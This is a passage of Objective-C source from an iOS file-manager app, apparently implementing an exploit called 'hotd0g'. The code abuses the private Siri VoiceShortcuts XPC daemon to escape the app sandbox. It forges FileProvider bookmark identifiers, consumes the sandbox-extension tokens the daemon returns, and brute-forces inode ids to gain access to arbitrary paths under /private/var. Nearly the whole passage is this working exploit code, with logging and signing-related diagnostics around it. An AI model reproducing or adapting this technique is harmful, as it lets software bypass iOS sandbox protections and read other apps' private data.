// bookmark is itself a FileProvider bookmark; otherwise resolving it gives
// temporary access so CloudDocs and the other provider folders can be
// bookmarked. Every step is logged, so one device run shows what exists.
static BOOL wq_hd_find_automatic_carrier(NSData **outBM, NSString **outBlob)
{
    // BAIJ STORE' own Documents folder is shared in Files (On My iPhone →
    // BAIJ STORE: UIFileSharingEnabled), so it may belong to the LocalStorage
    // domain and its bookmark carry a FileProvider identifier. Needs no
    // access to anything else; logged either way.
    NSString *ownDocs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    if (ownDocs.length && wq_hd_carrier_from(ownDocs, outBM, outBlob)) {
        wq_log(@"hotdog: carrier is BAIJ STORE' own Documents folder");
        return YES;
    }

    NSString *docs = [kLibraryRoot stringByAppendingPathComponent:@"Mobile Documents"];
    NSData *docsBM = nil;
    NSError *docsError = nil;
    if (wq_hd_bookmark_for(docs, &docsBM, &docsError) && docsBM.length) {
        if (wq_hd_carrier_from_bookmark(docsBM, outBM, outBlob)) {
            wq_log(@"hotdog: carrier is the Mobile Documents bookmark");
            return YES;
        }
        // Access to the folder first, or a denied parent looks like a missing
        // CloudDocs directory when its bookmark is made below.
        NSData *scope = nil;
        NSString *error = nil;
        if (wq_hd_resolve_bookmark(docsBM, NULL, &scope, 4.0, &error) && scope.length) {
            // Held like the other extra extensions, so the oldest are
            // released: consumed and dropped, each search leaked one.
            wq_hd_hold_extra(wq_hd_consume_scope(scope), @"Mobile Documents bootstrap");
            wq_log(@"hotdog: Mobile Documents bootstrap granted");
        } else {
            wq_log(@"hotdog: Mobile Documents bootstrap failed (%@)", error ?: @"no token");
        }
    } else {
        wq_log(@"hotdog: Mobile Documents bookmark failed (%@ %ld)", docsError.domain, (long)docsError.code);
    }

    for (NSString *candidate in wq_hd_mobile_document_candidates()) {
        if (wq_hd_carrier_from(candidate, outBM, outBlob)) return YES;
    }
    if (wq_hd_scan_carrier_dir(docs, 2, outBM, outBlob)) {
        wq_log(@"hotdog: carrier from a Mobile Documents child");
        return YES;
    }
    if (wq_hd_file_provider_storage_carrier(outBM, outBlob)) return YES;
    return NO;
}

#endif

static void wq_hd_install_carrier(NSData *bm, NSString *blob)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    gCarrierBM = bm;
    gCarrierBlob = blob;
    gHDCarrierSearched = YES;
    [NSUserDefaults.standardUserDefaults setObject:bm forKey:kWQHotdogCarrierPref];
    [lock unlock];
    wq_hd_clear_failures();
}

// Prefer the explicitly chosen/persisted carrier. Only when none exists, try
// the automatic sources above. Unlike dispatch_once, this cache can be
// replaced after a successful picker result even when the first lookup failed.
#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
static BOOL wq_hd_carrier(NSData **outBM, NSString **outBlob)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    if (gCarrierBM.length && gCarrierBlob.length) {
        if (outBM) *outBM = gCarrierBM;
        if (outBlob) *outBlob = gCarrierBlob;
        [lock unlock];
        return YES;
    }
    CFAbsoluteTime now = CFAbsoluteTimeGetCurrent();
    if (gHDCarrierSearched && now - gHDLastCarrierAttempt < kWQHDCarrierSearchRetry) {
        [lock unlock];
        return NO;
    }
    gHDCarrierSearched = YES;
    gHDLastCarrierAttempt = now;
    [lock unlock];

    NSData *bm = nil;
    NSString *blob = nil;
    NSData *saved = [NSUserDefaults.standardUserDefaults dataForKey:kWQHotdogCarrierPref];
    if (wq_hd_carrier_from_bookmark(saved, &bm, &blob)) {
        wq_hd_install_carrier(bm, blob);
        wq_log(@"hotdog: using saved FileProvider carrier");
    } else {
        if (saved) [NSUserDefaults.standardUserDefaults removeObjectForKey:kWQHotdogCarrierPref];
        if (wq_hd_find_automatic_carrier(&bm, &blob)) {
            wq_hd_install_carrier(bm, blob);
        }
    }
    BOOL ok = bm.length && blob.length;
    if (!ok) {
        NSString *reason = WQLocalized(@"no FileProvider carrier; choose a folder under On My iPhone in hotd0g Local Setup");
        wq_log(@"hotdog: %@", reason);
        wq_hd_set_status(reason);
    } else if (outBM && outBlob) {
        *outBM = bm;
        *outBlob = blob;
    }
    return ok;
}

#endif

BOOL wq_hotdog_set_carrier_url(NSURL *url)
{
    if (!url.isFileURL) return NO;
    NSData *bm = nil;
    NSString *blob = nil;
    if (!wq_hd_carrier_from_url(url, url.lastPathComponent ?: @"picked item", &bm, &blob)) return NO;
    wq_hd_install_carrier(bm, blob);
    wq_log(@"hotdog: local carrier saved (%lu bookmark bytes)", (unsigned long)bm.length);
    return YES;
}

BOOL wq_hotdog_has_carrier(void)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    BOOL ready = gCarrierBM.length && gCarrierBlob.length;
    [lock unlock];
    if (ready) return YES;
    NSData *saved = [NSUserDefaults.standardUserDefaults dataForKey:kWQHotdogCarrierPref];
    if (wq_hd_carrier_from_bookmark(saved, NULL, NULL)) return YES;
    // BAIJ STORE' own Documents folder (shared in Files under On My iPhone).
    NSString *ownDocs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSData *ownBM = nil;
    if (ownDocs.length && wq_hd_bookmark_for(ownDocs, &ownBM, NULL) && wq_hd_carrier_from_bookmark(ownBM, NULL, NULL)) return YES;
    // A cheap look at the automatic sources: bookmark creation only, no XPC.
    // With iCloud Drive on, the Mobile Documents bookmark itself, or the
    // CloudDocs folder inside it, carries a FileProvider identifier even when
    // listing the folder is denied.
    NSString *docs = [kLibraryRoot stringByAppendingPathComponent:@"Mobile Documents"];
    NSData *docsBM = nil;
    if (wq_hd_bookmark_for(docs, &docsBM, NULL) && wq_hd_carrier_from_bookmark(docsBM, NULL, NULL)) return YES;
    NSData *cloudBM = nil;
    if (wq_hd_bookmark_for([docs stringByAppendingPathComponent:@"com~apple~CloudDocs"], &cloudBM, NULL) &&
        wq_hd_carrier_from_bookmark(cloudBM, NULL, NULL)) return YES;
    if ([[NSFileManager.defaultManager contentsOfDirectoryAtPath:docs error:NULL] count]) return YES;
    return NO;
}

void wq_hotdog_reset(void)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    gHDConnected = NO;
    gHDServiceRefused = NO;
    gHDIdentityProblem = nil;
    gHDLastConnectFailure = 0;
    gHDLastCarrierAttempt = 0;
    gCarrierBM = nil;
    gCarrierBlob = nil;
    gHDCarrierSearched = NO;
    [gHDFailedPaths removeAllObjects];
    gHDStatus = @"reset; not probed yet";
    [lock unlock];
}

#pragma mark - connection

#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR

typedef struct __SecTask *WQHDTaskRef;
extern WQHDTaskRef SecTaskCreateFromSelf(CFAllocatorRef allocator);
extern CFTypeRef SecTaskCopyValueForEntitlement(WQHDTaskRef task, CFStringRef entitlement, CFErrorRef *error);

static BOOL wq_hd_bool_entitlement(CFStringRef key)
{
    WQHDTaskRef task = SecTaskCreateFromSelf(kCFAllocatorDefault);
    if (!task) return NO;
    CFTypeRef value = SecTaskCopyValueForEntitlement(task, key, NULL);
    CFRelease(task);
    if (!value) return NO;
    BOOL on = (CFGetTypeID(value) == CFBooleanGetTypeID()) && CFBooleanGetValue((CFBooleanRef)value);
    CFRelease(value);
    return on;
}

BOOL wq_hotdog_entitled(void)
{
    return wq_hd_bool_entitlement(CFSTR("com.apple.developer.siri")) ||
           wq_hd_bool_entitlement(CFSTR("get-task-allow"));
}

extern CFStringRef SecTaskCopySigningIdentifier(WQHDTaskRef task, CFErrorRef *error);

// Whether LaunchServices has a record of BAIJ STORE under this bundle ID, as
// siriactionsd asks it (+[LSBundleRecord bundleRecordWithBundleIdentifier:
// allowPlaceholder:error:]): 1 yes, 0 no, -1 couldn't ask. BAIJ STORE' sandbox
// refuses lookups by ID, even its own (-10814, -54 on iPadOS 27.0.1), so it
// asks for the current process's record and compares the ID.
static int wq_hd_ls_record_exists(NSString *bundleID)
{
    Class bundleRecord = NSClassFromString(@"LSBundleRecord");
    SEL current = NSSelectorFromString(@"bundleRecordForCurrentProcess");
    if ([bundleRecord respondsToSelector:current]) {
        id record = ((id (*)(id, SEL))objc_msgSend)(bundleRecord, current);
        if (!record) return 0;
        SEL identifier = NSSelectorFromString(@"bundleIdentifier");
        if (![record respondsToSelector:identifier]) return -1;
        NSString *recorded = ((id (*)(id, SEL))objc_msgSend)(record, identifier);
        return [recorded isKindOfClass:NSString.class] && [recorded isEqualToString:bundleID] ? 1 : 0;
    }
    // iOS 15/16 may not have it: the older proxy answers for its own app.
    Class proxyClass = NSClassFromString(@"LSApplicationProxy");
    SEL forIdentifier = NSSelectorFromString(@"applicationProxyForIdentifier:");
    SEL installed = NSSelectorFromString(@"isInstalled");
    if ([proxyClass respondsToSelector:forIdentifier]) {
        id proxy = ((id (*)(id, SEL, NSString *))objc_msgSend)(proxyClass, forIdentifier, bundleID);
        if (![proxy respondsToSelector:installed]) return -1;
        return ((BOOL (*)(id, SEL))objc_msgSend)(proxy, installed) ? 1 : 0;
    }
    return -1;
}

// siriactionsd only lets a third-party app connect when LaunchServices has a
// record under the bundle ID in its signature (WQSiriClientBundleID); a
// private com.apple.shortcuts.* entitlement is the only other way in, and
// com.apple.developer.siri isn't one. So a signer that writes another ID (or
// a wildcard) into application-identifier than the one the app is installed
// under, or an app iOS hasn't registered yet, gets the connection cut off:
// XPC interrupted, then 4097. Logs what the service sees and returns the
// reason for the user, or nil when the signature fits.
static NSString *wq_hd_identity_check(void)
{
    NSString *appID = nil, *signing = nil;
    WQHDTaskRef task = SecTaskCreateFromSelf(kCFAllocatorDefault);
    if (task) {
        CFTypeRef value = SecTaskCopyValueForEntitlement(task, CFSTR("application-identifier"), NULL);
        if (value && CFGetTypeID(value) == CFStringGetTypeID()) appID = CFBridgingRelease(value);
        else if (value) CFRelease(value);
        CFStringRef identifier = SecTaskCopySigningIdentifier(task, NULL);
        if (identifier) signing = CFBridgingRelease(identifier);
        CFRelease(task);
    }
    NSString *seen = WQSiriClientBundleID(appID, signing);
    NSString *installed = NSBundle.mainBundle.bundleIdentifier ?: @"";
    // Only BAIJ STORE' own record can be asked for; another ID is a mismatch
    // whatever LaunchServices says about it.
    int record = seen.length && [seen isEqualToString:installed] ? wq_hd_ls_record_exists(seen) : -1;
    wq_log(@"hotdog: the Siri Shortcuts service identifies BAIJ STORE as \"%@\" (from %@), installed as \"%@\"; LaunchServices record: %@",
           seen ?: @"(nothing)",
           appID.length ? [NSString stringWithFormat:@"application-identifier %@", appID]
                        : signing.length ? @"the signing identifier" : @"neither application-identifier nor signing identifier",
           installed, record == 1 ? @"yes" : record == 0 ? @"no" : @"unknown");
    if (!seen.length)
        return WQLocalized(@"The Siri Shortcuts service, which hotd0g goes through, only answers apps it can identify, and BAIJ STORE' signature has neither an application-identifier nor a signing identifier. Sign BAIJ STORE again with another tool.");
    if (installed.length && ![seen isEqualToString:installed] && WQSiriIDLooksLikeSignulous(seen))
        return WQLocalizedFormat(@"The Siri Shortcuts service, which hotd0g goes through, only answers installed apps. Signulous signed BAIJ STORE as \"%@\" but installed it as \"%@\". Sign it again in Signulous with Match provisioning identifier turned on (iOS installs it as a new app, so export your backups first).", seen, installed);
    if (installed.length && ![seen isEqualToString:installed])
        return WQLocalizedFormat(@"The Siri Shortcuts service, which hotd0g goes through, only answers installed apps. It identifies BAIJ STORE by its signature as \"%@\", but BAIJ STORE is installed as \"%@\". Sign BAIJ STORE again so that the application-identifier matches the bundle ID (some signers change one but not the other).", seen, installed);
    // iOS 16 and 17 need the entitlement (iPadOS 17.7.11 cut off an install
    // without one and answered the .tipa); iOS 27.0.1 falls back to the
    // signing identifier; 18 and 26 are untested, and TrollStore Lite runs
    // there too. This only runs once the service has cut BAIJ STORE off, and
    // then an install without the entitlement is best fixed with the .tipa
    // on any version (TrollStore keeps the IPA's entitlements, and the
    // release IPA has none: entitlements.plist stays portable).
    if (!appID.length)
        return WQLocalized(@"The Siri Shortcuts service, which hotd0g goes through, cut BAIJ STORE off, and this install's signature has no application-identifier, which the service needs at least on iOS 16 and 17 (TrollStore keeps the IPA's own entitlements, and WQFiles.ipa has none). Install WQFiles-trollstore.tipa from the release with TrollStore; your data stays.");
    if (record == 0)
        return WQLocalizedFormat(@"The Siri Shortcuts service, which hotd0g goes through, only answers apps iOS has registered, and iOS has no record of BAIJ STORE (%@) yet. Restart the device; on a jailbroken device, uicache registers it too.", seen);
    return nil;
}

static void wq_hd_load_frameworks(void)
{
    // So the daemon's real VCVoiceShortcutManagerXPCInterface protocol is
    // defined in this process and the wire signature can't be ours to get
    // wrong. Failures are harmless: the local declaration above is the fallback.
    static const char *const frameworks[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (size_t i = 0; i < sizeof(frameworks) / sizeof(frameworks[0]); i++)
        (void)dlopen(frameworks[i], RTLD_NOW | RTLD_LOCAL);
}

static int wq_hd_mach_lookup_status(void)
{
    typedef int (*sandbox_check_fn)(pid_t, const char *, int, ...);
    static sandbox_check_fn check;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ check = (sandbox_check_fn)dlsym(RTLD_DEFAULT, "sandbox_check"); });
    if (!check) return -1;
    // SANDBOX_FILTER_GLOBAL_NAME = 2, with no extra flags (Darwin rejects EINVAL otherwise).
    return check(getpid(), "mach-lookup", 2, "com.apple.siri.VoiceShortcuts.xpc");
}

static id<WQHDVoiceShortcuts> gProxy;
static id gConnection;

static BOOL wq_hd_resolve_bookmark(NSData *bm, NSString **outURL, NSData **outScope,
                                   NSTimeInterval timeout, NSString **outError);

// One probe connection, using the daemon's real protocol when available and
// a local declaration otherwise. Returns the live connection and proxy only
// after the daemon actually replied: a proxy object is never nil, so a bare
// "remoteObjectProxy" is not evidence that the service is reachable.
static BOOL wq_hd_probe_connection(BOOL useLocalProtocol, NSData *selfBM,
                                   id *outConn, id<WQHDVoiceShortcuts> *outProxy,
                                   NSString **outError, NSInteger *outCode)
{
    Class connClass = NSClassFromString(@"NSXPCConnection");
    Class ifaceClass = NSClassFromString(@"NSXPCInterface");
    if (!connClass || !ifaceClass) {
        if (outError) *outError = @"NSXPCConnection unavailable";
        return NO;
    }
    id<WQHDXPCConnection> conn = [(id<WQHDXPCConnection>)[connClass alloc]
        initWithMachServiceName:@"com.apple.siri.VoiceShortcuts.xpc" options:0];
    if (!conn) {
        if (outError) *outError = @"could not open com.apple.siri.VoiceShortcuts.xpc";
        return NO;
    }
    Protocol *real = useLocalProtocol ? nil : NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    id<WQHDXPCInterface> iface = [(id<WQHDXPCInterface>)ifaceClass
        interfaceWithProtocol:real ?: @protocol(WQHDVoiceShortcuts)];
    if (!real) {
        Class wrapper = NSClassFromString(@"FPSandboxingURLWrapper");
        SEL resolve = @selector(resolveBookmarkData:completion:);
        if (wrapper) {
            NSSet *existing = [iface classesForSelector:resolve argumentIndex:0 ofReply:YES];
            NSMutableSet *allowed = existing ? [existing mutableCopy] : [NSMutableSet set];
            [allowed addObject:wrapper];
            [iface setClasses:allowed forSelector:resolve argumentIndex:0 ofReply:YES];
        }
    }
    conn.remoteObjectInterface = (NSXPCInterface *)iface;
    // Compared by address only: a weak reference is already nil when a
    // connection that lost the race to become the current one is released,
    // and "nil" was then taken to mean the current one.
    const void *identity = (__bridge const void *)(id)conn;
    [conn setInterruptionHandler:^{
        wq_log(@"hotdog: VoiceShortcuts XPC interrupted");
    }];
    [conn setInvalidationHandler:^{
        NSRecursiveLock *lock = wq_hd_lock();
        [lock lock];
        if ((__bridge const void *)gConnection == identity) {
            gProxy = nil;
            gConnection = nil;
            gHDConnected = NO;
        }
        [lock unlock];
        wq_log(@"hotdog: VoiceShortcuts XPC invalidated");
    }];
    [conn resume];

    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block BOOL replied = NO;
    __block NSError *xpcError = nil;
    id<WQHDVoiceShortcuts> proxy = [conn remoteObjectProxyWithErrorHandler:^(NSError *error) {
        if (!xpcError) xpcError = error;
        dispatch_semaphore_signal(sem);
    }];
    @try {
        [proxy resolveBookmarkData:wq_hd_outgoing_bookmark(selfBM, YES) completion:^(FPSandboxingURLWrapper *__unused wrapper, NSData *__unused reply, NSError *error) {
            replied = YES;
            if (error && !xpcError) xpcError = error;
            dispatch_semaphore_signal(sem);
        }];
    } @catch (NSException *ex) {
        if (outError) *outError = [NSString stringWithFormat:@"resolveBookmarkData raised: %@", ex.reason ?: ex.name];
        [conn invalidate];
        return NO;
    }
    BOOL timedOut = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(3 * NSEC_PER_SEC))) != 0;
    if (timedOut || !replied || xpcError) {
        if (outCode) *outCode = xpcError ? xpcError.code : (timedOut ? -1001 : -1);
        if (outError) {
            *outError = timedOut ? @"VoiceShortcuts XPC timed out (3s)"
                : xpcError ? [NSString stringWithFormat:@"%@ (%ld)", xpcError.domain, (long)xpcError.code]
                           : @"VoiceShortcuts XPC did not reply";
        }
        [conn invalidate];
        return NO;
    }
    if (outConn) *outConn = (id)conn;
    if (outProxy) *outProxy = proxy;
    return YES;
}

// Connect and prove the daemon answers. A failure is retried after a short
// delay (a cold siriactionsd) and once more with the local protocol (the real
// protocol can be absent on some releases). The result is remembered, so a
// broken signature does not make every grant wait five seconds.
static BOOL wq_hd_connect(NSString **outError)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    if (gHDConnected && gConnection && gProxy) {
        [lock unlock];
        return YES;
    }
    CFAbsoluteTime now = CFAbsoluteTimeGetCurrent();
    if (gHDLastConnectFailure && now - gHDLastConnectFailure < kWQHDConnectRetry) {
        [lock unlock];
        return NO;
    }
    [lock unlock];

    wq_hd_load_frameworks();
    NSString *tmp = NSTemporaryDirectory() ?: NSHomeDirectory();
    NSData *selfBM = nil;
    if (!wq_hd_bookmark_for(tmp, &selfBM, NULL) || !selfBM.length) {
        wq_hd_set_status(@"connection failed: could not bookmark the app's own folder");
        if (outError) *outError = @"self bookmark failed";
        return NO;
    }
    int mach = wq_hd_mach_lookup_status();
    if (mach > 0) wq_log(@"hotdog: sandbox_check(mach-lookup com.apple.siri.VoiceShortcuts.xpc) = denied (%d)", mach);

    id conn = nil;
    id<WQHDVoiceShortcuts> proxy = nil;
    NSString *error = nil;
    NSInteger code = 0;
    BOOL ok = wq_hd_probe_connection(NO, selfBM, &conn, &proxy, &error, &code);
    if (!ok) {
        // A cold siriactionsd can interrupt the first connection (4097).
        usleep(code == 4097 ? 150000 : 300000);
        ok = wq_hd_probe_connection(NO, selfBM, &conn, &proxy, &error, &code);
        // The real protocol can be missing or have a different reply shape on
        // an older release; the local declaration is the documented fallback.
        if (!ok) ok = wq_hd_probe_connection(YES, selfBM, &conn, &proxy, &error, &code);
    }

    if (!ok) {
        BOOL hasSiri = wq_hd_bool_entitlement(CFSTR("com.apple.developer.siri"));
        BOOL hasDev = wq_hd_bool_entitlement(CFSTR("get-task-allow"));
        BOOL hasProto = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface") != nil;
        // 4097: the connection was cut off. siriactionsd does that to an app
        // whose signature names no app iOS knows (wq_hd_identity_check;
        // reproduced on iPadOS 27.0.1 with a mismatched application-identifier),
        // and a stuck service does it too. Siri and get-task-allow play no part.
        NSString *identity = code == 4097 ? wq_hd_identity_check() : nil;
        NSString *hint = identity ? @"; the Siri Shortcuts service doesn't recognize this app's signature (see the line above)"
            : code == 4097 ? @"; the Siri Shortcuts service isn't answering (the signature names an installed app, so a restart is the next step)" : @"";
        NSString *detail = [NSString stringWithFormat:@"%@ [siri=%d dev=%d proto=%d sb=%d%@]",
                            error ?: @"VoiceShortcuts XPC failed", hasSiri ? 1 : 0, hasDev ? 1 : 0,
                            hasProto ? 1 : 0, mach, hint];
        wq_log(@"hotdog: VoiceShortcuts XPC %@", detail);
        // EPERM on BAIJ STORE' own folder (seen on iOS 15.8.8 after many grants)
        // or 4097, the connection cut off (iOS 16.5): either way the service
        // isn't working, and restarting the device restarts it.
        BOOL refused = ([error hasPrefix:@"NSPOSIXErrorDomain"] && code == EPERM) ||
                       ([error hasPrefix:@"NSCocoaErrorDomain"] && code == 4097);
        if (refused && !identity) wq_log(@"hotdog: the Siri Shortcuts service isn't working; restarting the device (or, jailbroken, killing siriactionsd) restarts it");
        wq_hd_set_status([@"connection failed: " stringByAppendingString:detail]);
        if (outError) *outError = detail;
        [lock lock];
        gHDLastConnectFailure = CFAbsoluteTimeGetCurrent();
        gHDConnected = NO;
        gHDServiceRefused = refused;
        gHDIdentityProblem = identity;
        [lock unlock];
        return NO;
    }

    [lock lock];
    gConnection = conn;
    gProxy = proxy;
    gHDServiceRefused = NO;
    gHDIdentityProblem = nil;
    gHDConnected = YES;
    gHDLastConnectFailure = 0;
    [lock unlock];
    wq_log(@"hotdog: connected to VoiceShortcuts");
    // Once, for comparison with Logs where the service cuts BAIJ STORE off.
    static dispatch_once_t identityLogged;
    dispatch_once(&identityLogged, ^{ (void)wq_hd_identity_check(); });
    return YES;
}

// One synchronous resolveBookmarkData: round trip. Returns the scope token
// (the sandbox extension) and the path the daemon resolved to, or nil.
static BOOL wq_hd_resolve_bookmark(NSData *bm, NSString **outPath, NSData **outScope,
                                   NSTimeInterval timeout, NSString **outError)
{
    if (outPath) *outPath = nil;
    if (outScope) *outScope = nil;
    if (!bm.length) {
        if (outError) *outError = @"empty bookmark";
        return NO;
    }
    if (!wq_hd_connect(outError)) return NO;
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    id<WQHDXPCConnection> connection = gConnection;
    [lock unlock];
    if (!connection) {
        if (outError) *outError = @"no VoiceShortcuts proxy";
        return NO;
    }
    __block NSData *scope = nil;
    __block NSString *path = nil;
    __block NSData *promiseScope = nil;
    __block NSData *originalScope = nil;
    __block NSError *resolveError = nil;
    __block NSString *kvcError = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    // A proxy of its own: NSXPC calls either the reply or the proxy's error
    // handler. The shared proxy's handler belonged to the connection probe,
    // so a service that died during this call was only noticed by timeout.
    __block NSError *connectionError = nil;
    id<WQHDVoiceShortcuts> proxy = [connection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        connectionError = error;
        dispatch_semaphore_signal(sem);
    }];
    @try {
        [proxy resolveBookmarkData:wq_hd_outgoing_bookmark(bm, NO) completion:^(FPSandboxingURLWrapper *wrapper, NSData *__unused reply, NSError *error) {
            id w = (id)wrapper;
            if (w) {
                // Types are checked: the reply comes from another process.
                // The token and the path first, each optional key on its own:
                // iOS 15's wrapper has no promiseScope or original document,
                // and reading them in one statement threw away the token too
                // (every folder refused on iPadOS 15.8.8).
                @try {
                    id t = [w valueForKey:@"scope"];
                    if ([t isKindOfClass:NSData.class]) scope = t;
                    id u = [w valueForKey:@"url"];
                    if ([u isKindOfClass:NSURL.class]) path = [u path];
                } @catch (NSException *ex) {
                    kvcError = ex.reason;
                }
                @try {
                    id p = [w valueForKey:@"promiseScope"];
                    if ([p isKindOfClass:NSData.class]) promiseScope = p;
                } @catch (NSException *__unused ex) {}
                @try {
                    id o = [[w valueForKey:@"originalDocumentURLWrapper"] valueForKey:@"scope"];
                    if ([o isKindOfClass:NSData.class]) originalScope = o;
                } @catch (NSException *__unused ex) {}
            }
            if (error) resolveError = error;
            dispatch_semaphore_signal(sem);
        }];
    } @catch (NSException *ex) {
        if (outError) *outError = [NSString stringWithFormat:@"resolveBookmarkData raised: %@", ex.reason ?: ex.name];
        return NO;
    }
    BOOL timedOut = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(timeout * NSEC_PER_SEC))) != 0;
    if (timedOut || connectionError) {
        // The service is gone or not answering. Without this, every folder
        // waited out the full timeout for each of its three attempts while
        // the route still counted as working. Drop the connection and let
        // the connect retry delay make the following grants fail at once.
        NSString *reason = timedOut ? [NSString stringWithFormat:@"no reply within %.0f s", timeout]
            : [NSString stringWithFormat:@"%@ %ld", connectionError.domain, (long)connectionError.code];
        wq_log(@"hotdog: resolveBookmarkData failed (%@); dropping the connection", reason);
        [lock lock];
        if ((id)gConnection == (id)connection) {
            gProxy = nil;
            gConnection = nil;
        }
        gHDConnected = NO;
        gHDLastConnectFailure = CFAbsoluteTimeGetCurrent();
        // 4097: the connection was cut off, i.e. the service isn't running.
        // A timeout alone doesn't say that; the next connection test decides.
        if ([connectionError.domain isEqualToString:NSCocoaErrorDomain] && connectionError.code == 4097)
            gHDServiceRefused = YES;
        [lock unlock];
        [connection invalidate];
        wq_hd_set_status([@"connection lost: " stringByAppendingString:reason]);
        if (outError) *outError = timedOut ? @"resolveBookmarkData got no reply" : reason;
        return NO;
    }
    // The wrapper can carry two more extensions (a promised file, the original
    // document); consume them so the grant is complete.
    if (promiseScope.length) wq_hd_hold_extra(wq_hd_consume_scope(promiseScope), @"promised file");
    if (originalScope.length) wq_hd_hold_extra(wq_hd_consume_scope(originalScope), @"original document");
    if (!scope.length) {
        NSString *reason = kvcError.length ? kvcError
            : resolveError ? [NSString stringWithFormat:@"%@ %ld", resolveError.domain, (long)resolveError.code]
                           : @"no scope token in reply";
        if (outError) *outError = reason;
        return NO;
    }
    if (outPath) *outPath = path;
    if (outScope) *outScope = scope;
    return YES;
}

// Forge "fp:/<blob>/<provider>/<domain>/<item>", resolve it and consume the
// token. Returns the handle (>= 0) and the resolved path, or a negative code.
static int64_t wq_hd_resolve_item(NSString *provider, NSString *domain, NSString *item, NSString **outPath)
{
    if (outPath) *outPath = nil;
    NSData *carrier = nil;
    NSString *blob = nil;
    if (!wq_hd_carrier(&carrier, &blob)) return -4;
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, domain ?: @"", item];
    NSData *forged = wq_bm_rebuild(carrier, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101);
    if (!forged) return -4;
    NSString *resolved = nil;
    NSData *scope = nil;
    if (!wq_hd_resolve_bookmark(forged, &resolved, &scope, 8.0, NULL)) return -4;
    int64_t handle = wq_hd_consume_scope(scope);
    if (handle < 0) return -5;
    if (outPath) *outPath = resolved;
    return handle;
}

static NSMutableDictionary<NSString *, NSNumber *> *gHDKnownInodes;

// LocalStorage resolves fid=<inode>. The inode comes from lstat when the
// path's metadata is readable; otherwise walk down from the data-volume home,
// granting each directory so the next component can be listed.
static unsigned long long wq_hd_inode(NSString *path)
{
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) == 0 && st.st_ino) return st.st_ino;

    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    if (!gHDKnownInodes) gHDKnownInodes = [NSMutableDictionary new];
    NSNumber *known = gHDKnownInodes[path];
    [lock unlock];
    if (known.unsignedLongLongValue) return known.unsignedLongLongValue;

    unsigned long long curIno = 0;
    NSString *curPath = nil;
    // The boot-root search below probes up to 512 inode ids, each an XPC round
    // trip. If the Shortcuts daemon answers slowly, that can run for minutes
    // and the UI appears hung. Stop after a wall-clock budget: a slow daemon
    // then fails fast and the caller falls back (worse_query, or the picker).
    CFAbsoluteTime inodeDeadline = CFAbsoluteTimeGetCurrent() + 8.0;
    for (NSString *boot in @[@"/private/var/mobile", @"/private/var"]) {
        if (!wq_hd_under(path, boot)) continue;
        NSNumber *rootKnown = nil;
        [lock lock];
        rootKnown = gHDKnownInodes[boot];
        [lock unlock];
        if (rootKnown.unsignedLongLongValue) {
            curIno = rootKnown.unsignedLongLongValue;
            curPath = boot;
            break;
        }
        struct stat bootStat;
        if (lstat(boot.fileSystemRepresentation, &bootStat) == 0 && bootStat.st_ino) {
            curIno = bootStat.st_ino;
            curPath = boot;
            [lock lock];
            gHDKnownInodes[boot] = @(bootStat.st_ino);
            [lock unlock];
            break;
        }
        for (unsigned long long i = 1; i <= 512; i++) {
            if (CFAbsoluteTimeGetCurrent() > inodeDeadline) {
                wq_log(@"hotdog: inode search for %@ gave up after the time budget (daemon too slow)", boot);
                break;
            }
            NSString *resolved = nil;
            int64_t handle = wq_hd_resolve_item(kLocalStorageProvider, @"",
                                                [NSString stringWithFormat:@"fid=%llu", i], &resolved);
            if (handle < 0) continue;
            BOOL match = [wq_hd_norm(resolved ?: @"") isEqualToString:boot];
            wq_hd_release(handle);
            if (match) {
                curIno = i;
                curPath = boot;
                [lock lock];
                gHDKnownInodes[boot] = @(i);
                [lock unlock];
                break;
            }
        }
        if (curPath) break;
    }
    if (!curPath) return 0;

    NSUInteger start = curPath.pathComponents.count;
    NSArray<NSString *> *comps = path.pathComponents;
    for (NSUInteger i = start; i < comps.count; i++) {
        NSString *want = comps[i];
        NSString *nextPath = [curPath stringByAppendingPathComponent:want];
        [lock lock];
        NSNumber *step = gHDKnownInodes[nextPath];
        [lock unlock];
        if (step.unsignedLongLongValue) {
            curIno = step.unsignedLongLongValue;
            curPath = nextPath;
            continue;
        }
        struct stat child;
        if (lstat(nextPath.fileSystemRepresentation, &child) == 0 && child.st_ino) {
            curIno = child.st_ino;
            curPath = nextPath;
            [lock lock];
            gHDKnownInodes[curPath] = @(curIno);
            [lock unlock];
            continue;
        }
        NSString *ignored = nil;
        int64_t parent = wq_hd_resolve_item(kLocalStorageProvider, @"",
                                            [NSString stringWithFormat:@"fid=%llu", curIno], &ignored);
        if (parent < 0) return 0;
        DIR *d = opendir(curPath.fileSystemRepresentation);
        if (!d) { wq_hd_release(parent); return 0; }
        unsigned long long next = 0;
        struct dirent *e;
